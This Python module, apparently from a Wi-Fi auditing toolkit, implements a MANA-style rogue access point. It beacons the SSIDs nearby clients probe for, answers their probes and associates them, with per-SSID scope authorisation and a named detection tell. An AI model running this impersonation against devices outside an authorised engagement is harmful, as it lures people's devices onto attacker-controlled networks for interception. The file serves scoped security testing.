# Copyright (c) 2026, Kara Zajac
# SPDX-License-Identifier: BSD-3-Clause
"""MANA — beacon the SSID pool, so a client finds the network it is looking for.

PineAP's headline move: instead of one rogue AP, raise *every* network the
devices around you are asking for, so a client probing for a remembered SSID
finds it and associates. POMEGRANATE draws the names from recon's probe / SSID
pool (``pool.py``) — the networks clients actually probe for — or from a list the
operator gives, and beacons each as an open access point **in software** on a
monitor interface (``apframes.py`` builds the frames, as the enterprise twin
does), answering directed probes and taking clients through association.

It **transmits**, so it is scope-gated at the core like every red radio module —
and **per SSID**: each name is authorised on its own (``authorize_transmit``),
and only the in-scope ones are beaconed, so "impersonate all" is bounded to the
engagement's scope, fail-closed. A client that associates lands behind it exactly
as it does behind the rogue AP (the DHCP + captive-portal flow).

Modern clients mostly probe with no name and random MACs, so the live pool is
often thin and classic Karma is largely dead; this is the scoped, honest version
of the technique — strongest against a device that still reveals a preferred
network. Each impersonated SSID is beaconed from its own locally-administered
BSSID under one base OUI (``bssid_for``), so the set reads as one device wearing
many names — the very tell the blue ``manawatch`` detector catches.
"""
import hashlib
import socket
import threading
import time

from . import apframes, dot11, pool as pool_mod, radio, sniff
from .module import Module, ModuleError, audit_wifi, register

_RADIOTAP = b"\x00\x00\x08\x00\x00\x00\x00\x00"        # inject with defaults
_MON = "pomman0"                                       # the module's monitor vif
BASE_OUI = "02:00:5e"                                  # locally-administered OUI
DEFAULT_LIMIT = 16                                     # most SSIDs beaconed at once


# --- the pure core (host-tested) -----------------------------------------

def bssid_for(ssid, base=BASE_OUI):
    """a deterministic, locally-administered BSSID for @ssid: the @base OUI (its
    locally-administered bit forced on) in the first three octets, three octets
    of ``sha256(ssid)`` in the rest. Every impersonated network thus shares one
    OUI — one device wearing many names — while each is a distinct BSS."""
    oui = [int(x, 16) for x in base.split(":")][:3]
    while len(oui) < 3:
        oui.append(0)
    tail = hashlib.sha256(ssid.encode("utf-8", "replace")).digest()[:3]
    mac = bytes([oui[0] | 0x02, oui[1] & 0xff, oui[2] & 0xff, *tail])
    return ":".join(f"{b:02x}" for b in mac)


def select(candidates, in_scope, limit=DEFAULT_LIMIT):
    """the SSIDs to beacon: each distinct, non-empty @candidate that is in scope,
    order preserved, capped at @limit. @in_scope(ssid) -> bool is the core's own
    scope decision, so the selection can never exceed the engagement's scope."""
    out = []
    for ssid in candidates or []:
        if not ssid or ssid in out:
            continue
        if in_scope(ssid):
            out.append(ssid)
        if len(out) >= limit:
            break
    return out


def pool_ssids(stations):
    """the SSIDs clients are probing for, most-wanted first — the names worth
    impersonating, from recon's station picture (via pool.probe_pool)."""
    return [e["ssid"] for e in pool_mod.probe_pool(stations)]


# --- the module ----------------------------------------------------------

@register
class Mana(Module):
    NAME = "mana"
    SIDE = "red"
    INTERFACES = ("audit",)
    TRANSMITS = True

    def __init__(self, core):
        super().__init__(core)
        self._ssids = None          # an explicit list, or None to use the pool
        self._channel = 6
        self._limit = DEFAULT_LIMIT
        self._iface = None
        self._mon = None
        self._running = False
        self._error = None
        self._seq = 0
        self._beacons = []          # [(ssid, bssid)] currently advertised
        self._by_bssid = {}         # bssid -> ssid, for directed answers
        self._clients = {}          # client MAC -> {ssid, since}
        self._refused = []          # candidate SSIDs the scope refused
        self._stop = threading.Event()
        self._thread = None
        self._lock = threading.Lock()

    # --- lifecycle -----------------------------------------------------

    def configure(self, ssids=None, channel=None, limit=None):
        if self.running():
            raise ModuleError("mana: configure it before starting it")
        if ssids is not None:
            if isinstance(ssids, (list, tuple)):
                items = [str(s) for s in ssids]
            else:
                items = [s for s in str(ssids).split(",")]
            self._ssids = [s.strip() for s in items if s.strip()]
        if channel is not None:
            self._channel = int(channel)
        if limit is not None:
            self._limit = max(1, int(limit))

    def _candidates(self):
        """the SSIDs to try: the configured list, else recon's probe pool."""
        if self._ssids:
            return list(self._ssids)
        pic = self.core.recon_picture() or {}
        return pool_ssids(pic.get("stations", []))

    def start(self):
        if self.running():
            return
        # the scope gate, at the core and per SSID: only the in-scope names are
        # beaconed, so "impersonate all" never exceeds the engagement's scope.
        candidates = self._candidates()
        in_scope = lambda s: self.core.authorize_transmit(  # noqa: E731
            "ssid", s, module=self.NAME)[0]
        selected = select(candidates, in_scope, self._limit)
        self._refused = [s for s in candidates if s and s not in selected][:32]
        if not selected:
            why = "no candidate SSID is in scope" if candidates else \
                "no SSIDs to beacon (give --ssids or let recon fill the pool)"
            self._error = why
            raise ModuleError(f"mana: {why}")
        if not radio.available():
            raise ModuleError("mana: iw/ip not found (cannot drive the radio)")
        iface = audit_wifi(self.core.state_dir)
        if not iface:
            raise ModuleError("mana: no audit radio — give a Wi-Fi interface "
                              "the audit role first")
        try:
            self._mon = radio.monitor_up(iface, mon=_MON)
            radio.set_channel(self._mon, self._channel)
        except OSError as e:
            raise ModuleError(f"mana: {e}")
        with self._lock:
            self._beacons = [(s, bssid_for(s)) for s in selected]
            self._by_bssid = {b: s for s, b in self._beacons}
            self._clients = {}
        self._iface, self._error, self._seq = iface, None, 0
        self._running = True
        self._stop.clear()
        self._thread = threading.Thread(target=self._run, daemon=True)
        self._thread.start()
        self.core.log_event(event="mana.start", channel=self._channel,
                            ssids=selected, count=len(selected))

    def stop(self):
        if not self._running:
            return
        self._stop.set()
        t = self._thread
        if t is not None:
            t.join(timeout=2)
        self._thread = None
        if self._mon is not None:
            radio.monitor_down(self._mon)
            self._mon = None
        if self._iface:
            radio.link_up(self._iface)
        self._running = False
        self.core.log_event(event="mana.stop", count=len(self._beacons))

    def running(self):
        return self._thread is not None and self._thread.is_alive()

    # --- the software AP loop (monitor inject) -------------------------

    def _inject(self, sock, frame):
        self._seq = (self._seq + 1) & 0xfff
        try:
            sock.send(_RADIOTAP + frame)
        except OSError:
            pass

    def _run(self):
        try:
            sock = sniff.open_monitor(self._mon)
        except OSError as e:
            self._error = str(e)
            self._running = False
            return
        last_beacon = 0.0
        while not self._stop.is_set():
            now = time.monotonic()
            if now - last_beacon >= 0.1:            # beacon the whole pool
                for ssid, bssid in self._beacons:
                    self._inject(sock, apframes.beacon(bssid, ssid,
                                                       self._channel, self._seq))
                last_beacon = now
            try:
                pkt = sock.recv(4096)
            except socket.timeout:
                continue
            except OSError:
                break
            f = dot11.parse(pkt)
            if f.ok:
                self._handle(sock, f)
        try:
            sock.close()
        except OSError:
            pass

    def _handle(self, sock, f):
        sta = f.transmitter or f.addr2
        if not sta or sta in self._by_bssid:        # ignore our own frames
            return
        if f.name == "probe-req":
            # a directed probe for one of our names -> answer as that network
            ssid = f.ssid
            if ssid and ssid in self._by_bssid.values():
                self._inject(sock, apframes.probe_resp(
                    bssid_for(ssid), sta, ssid, self._channel, self._seq))
            return
        bssid = f.addr1                             # the BSS the client targets
        ssid = self._by_bssid.get(bssid)
        if ssid is None:
            return
        if f.name == "auth":
            self._inject(sock, apframes.auth_resp(bssid, sta, self._seq))
        elif f.name in ("assoc-req", "reassoc-req"):
            self._inject(sock, apframes.assoc_resp(bssid, sta, 1, self._seq))
            with self._lock:
                self._clients[sta] = {"ssid": ssid,
                                      "since": int(time.time())}
            self.core.log_event(event="mana.associate", client=sta, ssid=ssid)

    # --- reporting -----------------------------------------------------

    def beaconing(self):
        with self._lock:
            return [{"ssid": s, "bssid": b} for s, b in self._beacons]

    def clients(self):
        with self._lock:
            return [{"client": m, **v} for m, v in sorted(self._clients.items())]

    def status(self):
        running = self.running()                 # not under the lock (no re-lock)
        with self._lock:
            return {"running": running, "channel": self._channel,
                    "iface": self._iface, "limit": self._limit,
                    "source": "list" if self._ssids else "pool",
                    "beaconing": [{"ssid": s, "bssid": b}
                                  for s, b in self._beacons],
                    "count": len(self._beacons),
                    "clients": [{"client": m, **v}
                                for m, v in sorted(self._clients.items())],
                    "refused": list(self._refused), "error": self._error}
